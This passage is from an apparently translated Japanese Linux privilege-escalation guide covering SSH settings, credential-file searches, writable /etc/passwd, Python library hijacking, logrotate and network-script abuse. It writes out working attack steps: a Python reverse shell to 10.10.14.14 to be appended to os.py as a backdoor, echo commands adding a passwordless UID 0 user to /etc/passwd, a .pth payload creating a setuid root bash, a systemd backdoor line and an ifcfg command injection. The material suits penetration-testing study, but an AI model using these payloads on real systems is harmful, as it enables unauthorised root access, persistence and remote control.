ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

例については、**HTB の Valentine ボックス**を確認してください。

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Debian OpenSSL の予測可能な PRNG - CVE-2008-0166

影響を受ける Debian または派生版の OpenSSL ビルドで、過去の脆弱な期間中に生成された鍵は、乱数が予測可能な場合があります。ホストの現在のディストリビューションや修正済み OpenSSL バージョンだけでは、古い鍵がどのように生成されたかは判断できません。**対象の鍵**を適切な当時のブラックリストと照合し、その来歴を確認してください。Debian の[`ssh-vulnkey`マニュアル](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html)では、公開鍵と`authorized_keys`の確認方法が説明されており、[DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1)には OpenSSL の修正が記録されています。特権アカウントの`authorized_keys`にエントリがある場合、対応する秘密鍵を復元でき、かつ有効な SSH ポリシーでそのアカウントに対する鍵の使用が許可されている場合に限り、権限昇格の手掛かりとなります。弱い**ホスト**鍵自体はログイン認証情報ではありません。侵害された鍵を交換し、古い認証設定を削除してください。

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>SSH の注目すべき設定値

- **PasswordAuthentication：** パスワード認証を許可するかどうかを指定します。OpenSSH の上流版のデフォルトは`yes`ですが、ディストリビューションの設定で上書きされる場合があります。
- **PubkeyAuthentication：** 公開鍵認証を許可するかどうかを指定します。デフォルトは`yes`です。
- **PermitEmptyPasswords**：パスワード認証が許可されている場合、パスワードが空のアカウントへのログインをサーバーが許可するかどうかを指定します。デフォルトは`no`です。

### <span class="translation-source-anchor" id="login-control-files"></span>ログイン制御ファイル

これらのファイルは、誰がどのようにログインできるかに影響します：

- **`/etc/nologin`**：存在する場合、root 以外のログインをブロックし、ファイル内のメッセージを表示します。
- **`/etc/securetty`**：rootでログインできる場所を制限します（TTYの許可リスト）。
- **`/etc/motd`**：ログイン後に表示されるバナー（環境やメンテナンスの詳細が漏れる可能性があります）。

### PermitRootLogin

rootがsshを使ってログインできるかどうかを指定します。OpenSSHの上流版でのデフォルトは`prohibit-password`ですが、ディストリビューションの設定で上書きされることがあります。指定できる値：

- `yes`：rootはパスワードまたは秘密鍵を使ってログインできます
- `without-password`または`prohibit-password`：rootは秘密鍵を使った場合にのみログインできます
- `forced-commands-only`：rootは秘密鍵を使い、かつcommandsオプションが指定されている場合にのみログインできます
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>信頼されるSSHユーザー証明書認証局

`TrustedUserCAKeys`は、sshdが**ユーザー**証明書への署名に信頼する公開鍵を指定します。対応するCA秘密鍵を低い権限のユーザーが読み取れる場合、誰が証明書を取得できるか、またその証明書でどのアカウントプリンシパルとして認証できるかを確認してください。`AuthorizedPrincipalsFile`または`AuthorizedPrincipalsCommand`で受け入れる名前を制限できます。どちらも設定されていない場合、証明書には対象アカウント名が含まれていなければなりません。`PermitRootLogin prohibit-password`はrootのパスワード認証をブロックしますが、証明書認証は引き続き許可する場合があります。鍵のパスが露出しているだけではアクセスできる証拠にはなりません。公開鍵と秘密鍵のペア、有効な`Match`ルール、アカウントポリシー、鍵のパスフレーズ、失効状態、受け入れ可能な署名アルゴリズムを確認してください。列挙結果に秘密鍵のバイト列を含めないでください。[OpenSSHサーバー設定マニュアル](https://man.openbsd.org/sshd_config#TrustedUserCAKeys)を参照してください。

権限委譲ルールによって、ユーザーが鍵の所有者の権限で制限のない[証明書署名コマンド（`ssh-keygen -s`など）](https://man.openbsd.org/ssh-keygen#-s)を実行できる場合、現在のユーザーが秘密鍵を**読み取れなくても**、そのCA秘密鍵を使用できることがあります。許可されたコマンドと引数を正確に特定し、署名者アカウントによる鍵へのアクセス、有効なsshd設定で信頼される公開CA、対象アカウントで受け入れられるプリンシパル、証明書の有効期間、およびそのアカウントのログインポリシーと照合してください。署名コマンドの委譲や信頼されたCAファイルだけでは、別のアカウントにアクセスできる証拠にはなりません。受動的な列挙中にテスト証明書へ署名しないでください。

アカウントごとに異なるCA信頼経路については、[SSH証明書のプリンシパル区切り文字の混同](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion)を参照してください。

### AuthorizedKeysFile

ユーザー認証に使用できる公開鍵を含むファイルを指定します。ホームディレクトリに置き換えられる`%h`などのトークンを含めることができます。**絶対パスを指定する**（`/`で始まる）ことも、**ユーザーのホームディレクトリからの相対パスを指定する**こともできます。例：

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

この設定では、ユーザー「**testusername**」の**秘密**鍵でログインしようとすると、sshはその鍵の公開鍵を`/home/testusername/.ssh/authorized_keys`および`/home/testusername/access`にある公開鍵と照合します。

### ForwardAgent/AllowAgentForwarding

SSHエージェント転送を使うと、サーバー上に（パスフレーズ!なしの）鍵を置かずに、ローカルのSSH鍵を**使用できます**。これにより、ssh経由で**ホストに** **接続し**、そこからさらに別のホストへ**接続して** **最初のホストに**ある**鍵を** **使う**ことができます。

このオプションを`$HOME/.ssh.config`に次のように設定してください：

```
Host example.com
  ForwardAgent yes
```

ユーザーが別のマシンに移るたびに`Host`が`*`になっている場合、そのホストが鍵にアクセスできてしまうことに注意してください（これはセキュリティ上の問題です）。

`/etc/ssh_config`ファイルでこの**オプション**を**上書き**し、この設定を許可または禁止できます。\
`/etc/sshd_config`ファイルでは、キーワード`AllowAgentForwarding`を使ってssh-agent転送を**許可**または**禁止**できます（デフォルトは許可）。

環境内でAgent Forwardが設定されている場合は、**権限昇格に悪用できる可能性があるため**、次のページを確認してください。:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>興味深いファイル

### <span class="translation-source-anchor" id="profiles-files"></span>プロファイルファイル

`/etc/profile`ファイルと`/etc/profile.d/`配下のファイルは、ユーザーが新しいシェルを起動したときに実行される**スクリプト**です。したがって、これらのいずれかに**書き込む、または変更できれば、権限を昇格できます**。

```bash
ls -l /etc/profile /etc/profile.d/
```

不審なプロファイルスクリプトが見つかった場合は、**機密情報**が含まれていないか確認してください。

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd/Shadowファイル

OSによっては、`/etc/passwd`ファイルや`/etc/shadow`ファイルの名前が異なる場合や、バックアップが存在する場合があります。そのため、すべて**見つけて**、中に**ハッシュがあるかどうか**確認するために、それらを**読み取れるか確認する**ことをお勧めします。:

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

場合によっては、`/etc/passwd`（または同等の）ファイル内に**パスワードハッシュ**が見つかることがあります。

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>書き込み可能な /etc/passwd

まず、次のいずれかのコマンドでパスワードを生成します。

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

次に、ユーザー`hacker`を追加し、生成したパスワードを設定します。

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

例: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

これで`su`コマンドを使って`hacker:hacker`としてログインできます。

または、次の行を使ってパスワードなしのダミーユーザーを追加できます。\
警告: マシンの現在のセキュリティが低下するおそれがあります。

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

注: BSDプラットフォームでは、`/etc/passwd`は`/etc/pwd.db`および`/etc/master.passwd`にあり、`/etc/shadow`は`/etc/spwd.db`に名前が変更されています。

**機密ファイルに書き込めるか**確認してください。たとえば、**サービス設定ファイル**に書き込めますか？

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

たとえば、マシンで**tomcat**サーバーが実行されていて、**/etc/systemd/内にあるTomcatサービス設定ファイルを変更できる**場合、次の行を変更できます。:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

次回tomcatが起動したときに、バックドアが実行されます。

### <span class="translation-source-anchor" id="check-folders"></span>フォルダーを確認

次のフォルダーには、バックアップや興味深い情報が含まれている可能性があります: **/tmp**、**/var/tmp**、**/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root**（おそらく最後のフォルダーは読めませんが、試してみてください）

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>不審な場所／所有ファイル

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>過去数分間に変更されたファイル

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLite DBファイル

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

読み取り可能なアプリケーションデータベースでは、テーブル名とカラム名を確認し、ユーザー名やパスワードハッシュを探します。ハッシュの発見、そのパスワードの復元、そしてローカルアカウントでの再利用の立証は、それぞれ別の手順です。32文字の16進数文字列だけでは、MD5やアカウントへのアクセス権を推定できません。

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history、.sudo_as_admin_successful、profile、bashrc、httpd.conf、.plan、.htpasswd、.git-credentials、.rhosts、hosts.equiv、Dockerfile、docker-compose.yml ファイル

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

読み取り可能なシェル履歴に`sudo`コマンドと、それに続く短いパスワードらしき行が含まれている場合は、前後の行を手作業で確認します。通常の`sudo`プロンプトに入力したパスワードはシェル履歴に保存されません。後続の行は誤ってシェルに入力された可能性があるだけで、有効なパスワードの証拠ではありません。`.sudo_as_admin_successful`マーカーが記録するのは過去の使用であり、現在の認可状況ではありません。

### <span class="translation-source-anchor" id="hidden-files"></span>隠しファイル

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**PATH内のスクリプト／バイナリ**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Webファイル**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**バックアップ**

バックアップディレクトリ内の読み取り可能なファイルに加え、**名前**に`backup`を含むファイルも確認します。不透明な名前や暗号化された拡張子のアーカイブでも、古いアプリケーションデータが漏えいする可能性があります。暗号化されたアーカイブは、漏えいの可能性がある候補にすぎません。パスワードの復元、内容の確認、アプリケーションのハッシュの復元、およびそのパスワードがUnixアカウントで再利用されているかの確認は、それぞれ別個に検証すべき手順です。アーカイブ内にハッシュがあっても、ローカルログインが可能だとは言えません。

読み取り可能な仮想マシンのバックアップも同様に確認する価値があります。VirtualBoxの`.vbox`設定ファイルから接続された`.vdi`イメージを特定でき、暗号化されたディスクキーのメタデータが含まれている場合があります。[VirtualBoxのドキュメントによると、暗号化されたデータキーはVM設定ファイルに保存されます](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html)。オフラインでディスクを調査するには、設定ファイルとイメージの両方にアクセスできる必要があります。ゲストボリュームには独自の[LUKS暗号化レイヤー](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc)があり、別のキーが必要な場合があります。正規の手順で復号できたとしても、古いスクリプトや設定ファイルにパスワードが含まれている可能性があります。その認証情報がホストアカウントで現在も有効であること、また有効な`sudo`ポリシーで特権コマンドを実行できることを確認してから、ローカル権限昇格と判断してください。受動的な列挙中は、イメージのコピー、復号、マウントを行わずに、パスと権限を一覧化します。

読み取り可能なアーカイブを調べるときは、何かを展開する前にメンバー名を一覧表示します。ライブ環境のファイルが保護されていても、隠された認証ファイル、リカバリーコードのデータ、SSHキーが含まれている可能性があります。ファイル名は手掛かりにすぎないため、内容とアカウントでの再利用を個別に確認してください。

バックアップディレクトリ内にある**他のユーザーが所有する読み取り可能なアーカイブ**を優先して確認します。特にroot所有のアーカイブや、グループメンバーシップを通じてアクセスできるアーカイブが対象です。ライブ環境のコピーが保護されていても、古いアーカイブに設定情報や認証シークレットが含まれている場合があります。[Backrest](https://garethgeorge.github.io/backrest/)のようなローカルバックアップUIでは、サービスの実効アカウントと、低い権限のユーザーがその設定を読み取れるか、またはUIに認証できるかを確認します。その[フック](https://garethgeorge.github.io/backrest/docs/hooks)と[resticコマンドインターフェース](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto)は、デーモンのファイル権限とコマンド実行権限で動作する可能性があります。ループバックリスナーだけでは、影響は判断できません。Backrestの`passwordBcrypt`は、平文のパスワードではなく、[認証コード](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go)内のbase64エンコードされたbcryptハッシュです。公開されたアーカイブやUIを権限境界とみなす前に、サービスの識別情報、有効な認証情報、該当するプランまたはリポジトリへのアクセスを確認してください。

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>パスワードを含む既知のファイル

[**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)のコードを読むと、**パスワードを含む可能性のある複数のファイル**を検索することがわかります。\
同じ目的に使える**もう1つの興味深いツール**は、Windows、Linux、Macのローカルコンピューターに保存された多数のパスワードを取得するためのオープンソースアプリケーション、[**LaZagne**](https://github.com/AlessandroZ/LaZagne)です。

`/etc/guacamole/guacamole.properties`を読み取れる場合は、`mysql-*`、`postgresql-*`、または`sqlserver-*`のデータベース接続設定を確認してください。アカウントにGuacamoleのJDBCテーブルを読み取る権限がある場合、`guacamole_connection_parameter`には、保存済みのSSHの`username`、`password`、`private-key`、または`passphrase`が含まれている可能性があります。まず接続IDとパラメーター名を確認し、関連する行だけを調べてください。保存された値は、再利用可能なシークレットではなく、動的トークンやボールトへの参照である場合があります。[Guacamole JDBCスキーマ](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html)と[SSH接続パラメーター](https://guacamole.apache.org/doc/gug/configuring-guacamole.html)を参照してください。

[pswmパスワードマネージャー](https://github.com/Julynx/pswm#usage)は、デフォルトで暗号化されたボールトを`~/.local/share/pswm/pswm`に保存します。別のユーザーのボールトが見える場合は、その所有者と、自分のアカウントで実際に読み取れるかどうかを確認してください。ボールトのパスだけでは認証情報はわかりません。マスターパスワードの復元、再利用可能なアカウントパスワードの発見、そのアカウントの権限の確認は、それぞれ別の手順です。

[Passpieのデフォルトデータベース](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database)は`~/.passpie/`で、グループディレクトリ内に`.keys`キーリングと暗号化された`.pass`認証情報ファイルがあります。データベースディレクトリが見えても、それはパスの手掛かりにすぎません。キーと関連する暗号化エントリーへのアクセス、必要なマスターパスフレーズ、復元した認証情報がより高い権限を持つアカウントのものかどうかを確認してください。Passpieは[カスタムデータベースパス](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases)にも対応しているため、デフォルトのパスですべてを網羅できるわけではありません。自動列挙では、認証情報のエクスポートや鍵データの出力を行わず、メタデータを一覧表示してください。

### <span class="translation-source-anchor" id="logs"></span>ログ

ログを読める場合は、**興味深い情報や機密情報**を見つけられることがあります。ログが奇妙であればあるほど、（おそらく）興味深いものになります。\
また、設定が「**不適切**」（バックドアが仕込まれている？）な**監査ログ**の中には、この投稿で説明されているように、監査ログに**パスワードを記録**できるものもあります。 [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

ログを**読むには**、[**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group)グループが非常に役立ちます。

### <span class="translation-source-anchor" id="shell-files"></span>シェルファイル

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>一般的な認証情報の検索／正規表現

名前に「**password**」という単語が含まれるファイルや、**内容**にその単語が含まれるファイルも確認してください。また、ログ内のIPアドレスやメールアドレス、ハッシュの正規表現も確認してください。**内容**\
ここではこれらすべての方法を列挙しませんが、興味があれば[**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh)が実行する最後のチェックを確認してください。

## <span class="translation-source-anchor" id="writable-files"></span>書き込み可能なファイル

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Pythonライブラリの乗っ取り

Pythonスクリプトが**どこで**実行されるか分かっていて、そのフォルダーに**書き込める**か、**Pythonライブラリを変更できる**場合は、OSライブラリを変更してバックドアを仕込めます（Pythonスクリプトの実行場所に書き込める場合は、os.pyライブラリをコピーして貼り付けてください）。

**ライブラリにバックドアを仕込む**には、os.pyライブラリの末尾に次の行を追加します（IPとPORTを変更してください）。

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>`site.addsitedir()`で処理される書き込み可能な`.pth`ファイル

`site.addsitedir(DIR)`を`sys.path.append(DIR)`と同等だと考えないでください。`DIR`内のすべての`*.pth`ファイルも処理されます。`import`に空白またはタブが続く行は、Pythonコードとして実行されます。パスの行は代わりにサイトディレクトリを基準に解決され、存在する場合にのみ追加されます。<sup>[[38]](#references)</sup>

sudoで実行を許可された、またはその他の特権を持つPythonプログラムが、現在のユーザーまたはその所属グループが書き込み可能なディレクトリに対して`site.addsitedir()`を呼び出すと、権限昇格につながります。特権プログラムがインポートパスを設定している間、通常の処理が開始される前に`.pth`内のコードが実行されます。<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

実行可能な`.pth`の内容は1行に収める必要がありますが、セミコロンを使えば複数の文を記述できます。たとえば、root権限で実行されるとsetuid付きのBashコピーを作成できます。実効IDを維持するには、Bashを`-p`付きで起動します。<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

`-S`オプションは、Pythonによる`site`の自動初期化を無効にするだけです。`site`を明示的にインポートして`site.addsitedir()`を呼び出すプログラムを保護するものではありません。特権付きのインポートパスから攻撃者が書き込めるディレクトリを削除し、ディレクトリとその`.pth`ファイルの所有者が特権管理者であり、書き込み可能なのもその管理者のみであることを必須にしてください。<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>logrotateの悪用

特権で実行される`logrotate`のジョブは、ローテーション中に低権限ユーザーが置き換えたり転送したりできるディレクトリ配下のログを実際にローテーションすると、ユーザーをまたいだファイル書き込み経路を作り出す可能性があります。書き込み可能なログは手掛かりにすぎません。有効なルールと`create`、`olddir`、`su`ディレクティブ、スケジューラーの実効ユーザー、ログの親ディレクトリに対する書き込み権限と検索権限、さらにインストール済みのビルドとポリシーで保存先の変更が許可されるかを確認してください。また、起動ファイルへの書き込みがコマンド実行につながるには、その後に特権シェルが生成されたファイルを読み込む必要があります。ローテーションを実行したり競合状態を試みたりせずに、スケジュール、ルール、バージョンやパッケージ情報、パスのメタデータを調べてください。

> [!TIP]
> 脆弱性を悪用できるかどうかの境界として、`3.18.0`やバージョン文字列だけを基準にしないでください。[上流の変更履歴](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md)には、複数のリリースにわたるディレクトリおよびシンボリックリンクの堅牢化が記録されており、ディストリビューションが修正をバックポートしている場合もあります。[上流のマニュアル](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in)では、非特権ユーザーが管理するディレクトリ内のログをrootがローテーションする場合、`su`を使うことを推奨しています。有効なルールと実際の挙動を確認してください。

この脆弱性に関する詳しい情報は、こちらのページにあります：[https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)。<sup>[[37]](#references)</sup>

[**logrotten**](https://github.com/whotwagner/logrotten)を使ってこの脆弱性を悪用できます。

この脆弱性は[**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **（nginxのログ）** と非常によく似ています。そのため、ログを変更できることが分かった場合は、そのログを誰が管理しているかを確認し、ログをシンボリックリンクに置き換えて権限昇格できるかどうかを調べてください。

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/（CentOS/Red Hat）

**脆弱性の参照:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)。<sup>[[20]](#references)</sup>

低い権限のユーザーが`ifcfg-*`ファイルを作成または変更でき、**かつ**、特権で実行されるネットワーク有効化処理がそのファイルを読み込む場合、確認すべき手掛かりとなります。実際のファイルとディレクトリの権限、選択されたインターフェース、インストールされている`ifup`/`ifdown`の実装、およびそれを呼び出すユーザーを確認してください。ファイルが書き込み可能なだけでは、コードは実行されません。[Red HatのRHEL 7ネットワークガイド](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files)では、従来のネットワークスクリプトとNetworkManagerが区別されています: 後者が前者をそれ自体で起動することはありません。[RHEL 8のドキュメント](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) によると、標準の`ifup`/`ifdown`はNetworkManagerを使用し、オプションの従来型パッケージがシェルスクリプトを提供します。

特権で実行される従来型スクリプトを実際に使用しているシステムでは、引用符で囲まれず、シェルに読み込まれる`ifcfg-*`の代入（たとえば`NAME=`）によって、コード実行の境界を越える可能性があります。正確なパーサー、値、有効化経路を確認してください。ファイル名やNetworkManagerの存在だけから、シェルとして解釈されると推測しないでください。呼び出し元の入力を`ifcfg-*`ファイルに書き込み、その後、従来型の`ifup`を呼び出すことをsudoで許可されたラッパーが行う場合、呼び出し元がファイルを直接編集できなくても、この境界を越える別の経路になります。

例: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

（_Networkと/bin/idの間の空白に注意_）

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init、init.d、systemd、rc.d**

`/etc/init.d`ディレクトリには、**スクリプト**が格納されています。これは、**従来のLinuxサービス管理システム**であるSystem V init（SysVinit）のためのものです。これらのスクリプトには、サービスを`start`、`stop`、`restart`し、ときには`reload`するものが含まれています。これらは直接実行することも、`/etc/rc?.d/`にあるシンボリックリンクを介して実行することもできます。Red Hat系システムでの別のパスは`/etc/rc.d/init.d`です。

一方、`/etc/init`は**Upstart**に関連付けられています。UpstartはUbuntuで導入された、サービス管理タスク用の設定ファイルを使用する、より新しい**サービス管理**システムです。Upstartへの移行後も、互換性レイヤーにより、SysVinitスクリプトはUpstartの設定と併用されています。

**systemd**は最新の初期化・サービス管理システムとして登場し、デーモンのオンデマンド起動、自動マウント管理、システム状態のスナップショットなどの高度な機能を備えています。ファイルは、ディストリビューションのパッケージ用の`/usr/lib/systemd/`と、管理者による変更用の`/etc/systemd/system/`に整理されており、システム管理の手順が簡素化されています。<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>その他の手法

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>NFSによる権限昇格


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>制限付きシェルからの脱出


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### <span class="translation-source-anchor" id="cisco---vmanage"></span>シスコ - vManage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Androidのroot化フレームワーク：マネージャーチャネルの悪用

Androidのroot化フレームワークは一般に、システムコールをフックして、ユーザー空間のマネージャーに特権カーネル機能を公開します。マネージャーの認証が弱い場合（例：FDの順序に基づく署名チェックや脆弱なパスワード方式）、ローカルアプリがマネージャーになりすまし、すでにroot化されたデバイスでroot権限に昇格できる可能性があります。詳細と悪用方法はこちら：


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>正規表現ベースのexecによるVMware Toolsサービス検出のLPE（CWE-426）（CVE-2025-41244）

VMware Tools/Aria Operationsの正規表現ベースのサービス検出では、プロセスのコマンドラインからバイナリパスを抽出し、特権コンテキストで-vを付けて実行できます。制限の緩いパターン（例：\Sの使用）は、書き込み可能な場所（例：/tmp/httpd）に攻撃者が配置したリスナーに一致する可能性があり、rootとしての実行につながります（CWE-426 信頼できない検索パス）。<sup>[[27]](#references)</sup>

詳細と、他の検出／監視スタックにも適用できる一般化されたパターンはこちら：

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>カーネルセキュリティ保護

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>その他のヘルプ

[静的impacketバイナリ](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Linux/Unix権限昇格ツール

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Linuxのローカル権限昇格の手段を探すのに最適なツール：** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**：[https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)（-tオプション）\
